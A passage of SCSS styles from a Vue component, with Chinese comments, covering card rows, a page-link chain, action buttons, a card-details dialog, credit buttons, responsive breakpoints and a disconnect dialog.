      i {
        font-size: 14px;
        color: $primary-color;
      }

      strong {
        font-weight: 700;
        margin-left: 3px;
        color: $text-dark;
      }

      &:hover {
        transform: translateY(-1px);
      }
    }

    .no-data-hint {
      color: $info-color;
      font-size: 13px;
      padding: 5px 0;
      font-style: italic;
    }
  }

  /* 页面链路样式 */
  .page-link-history {
    border: none;
    padding: 0;
    margin-top: 8px;
    padding: 8px;
    background: none;
    border-radius: 6px;

    .link-chain-container {
      display: flex;
      flex-wrap: wrap;
      align-items: center;
      gap: 4px;
      padding: 8px 0;

      .link-item {
        display: flex;
        align-items: center;
        line-height: 1;

        .page-name-tag {
          padding: 4px 10px;
          border-radius: 4px;
          font-size: 12px;
          font-weight: 600;
          white-space: nowrap;
          transition: all 0.3s ease;
          cursor: pointer;

          &:hover {
            transform: scale(1.05);
            box-shadow: 0 1px 3px rgba(0, 0, 0, 0.1);
          }
        }

        .arrow-icon {
          font-size: 11px;
          margin: 0 4px;
        }
      }
    }
  }

  /* 操作按钮区域 */
  .action-buttons-group-v2 {
    display: flex;
    justify-content: flex-end;
    align-items: center;
    gap: 10px;
    padding-right: 20px;

    .el-button--mini {
      padding: 7px 12px;
      border-radius: 5px;
    }
  }
}

/* --- CardDetailsDialog 样式 --- */
.card-details-dialog-v2 {
  .device-json-text {
    font-family: monospace;
    white-space: pre-wrap;
    background-color: #f7f9fc;
    padding: 10px;
    border-radius: 4px;
    font-size: 13px;
    border: 1px solid #eee;
    overflow-x: auto;
  }
}

/* --- 按钮样式 --- */
.credit-btn {
  font-weight: bold;
  transition: all 0.3s ease;

  // 有卡片信息的样式
  &.has-card {
    background-color: #ff4d4f;
    border-color: #ff4d4f;
    color: #ffffff;

    &:hover:not(.is-disabled) {
      background-color: #ff7875;
      border-color: #ff7875;
      transform: translateY(-1px);
      box-shadow: 0 2px 8px rgba(255, 77, 79, 0.3);
    }

    &.is-disabled {
      background-color: #ffccc7;
      border-color: #ffccc7;
      color: #ffffff;
      opacity: 0.6;
    }
  }

  // 无卡片信息的样式
  &.no-card {
    background-color: #f5f5f5;
    border-color: #d9d9d9;
    color: #666666;

    &:hover:not(.is-disabled) {
      background-color: #e8e8e8;
      border-color: #bfbfbf;
    }

    &.is-disabled {
      background-color: #fafafa;
      border-color: #f0f0f0;
      color: #bfbfbf;
    }
  }
}

/* --- 响应式调整 --- */
@media (max-width: 1200px) {
  .card-row-wrapper {
    padding: 15px;
    margin: 8px 10px;
  }

  .data-tags-container {
    gap: 6px 8px;
  }

  .link-chain-container {
    gap: 4px 6px;
  }

  .status-meta-container .status-meta-top {
    gap: 10px;
  }

  .page-header-v2 .header-left-group {
    gap: 10px;
  }
}

@media (max-width: 768px) {
  .main-content-area-v2 {
    padding: 10px;
  }

  .card-row-wrapper {
    margin: 5px;
    padding: 15px;
  }

  .status-meta-container {
    flex-direction: column;
    align-items: flex-start;
    gap: 8px;
  }

  .action-buttons-group-v2 {
    justify-content: flex-start;
    flex-wrap: wrap;
  }

  .page-header-v2 {
    height: auto;
    padding: 10px;

    .header-content-wrapper {
      flex-direction: column;
      gap: 10px;
    }

    .header-left-group {
      flex-wrap: wrap;
      justify-content: center;
    }
  }
}

.icon-noLink {
  border: none;
  background: none;
  color: #ec382c;
}

/* 🌟🌟 断开连接对话框样式 */
.disconnect-dialog-content {
  p {
    margin-bottom: 15px;
    color: $text-dark;

    strong {
      color: $primary-color;
      background: $bg-color-light;
      padding: 2px 6px;
      border-radius: 3px;
      font-family: 'Courier New', monospace;
    }
  }

  .reason-input {
    margin-bottom: 15px;
  }

  .dialog-warning {
    display: flex;
    align-items: center;
    background: #fdf6ec;
    padding: 10px;
    border-radius: 4px;
    color: $warning-color;

    i {
      margin-right: 8px;
      font-size: 16px;
    }

    span {
      font-size: 13px;
    }
  }
}
// 直接在组件中添加下拉菜单样式，确保生效
.action-buttons-group-v2 {
  ::v-deep .el-dropdown-menu {
    min-width: 180px !important;
  }

  ::v-deep .el-dropdown-item {
    padding: 12px 20px !important;
    font-size: 16px !important;
    line-height: 1.6 !important;
  }
}
</style>
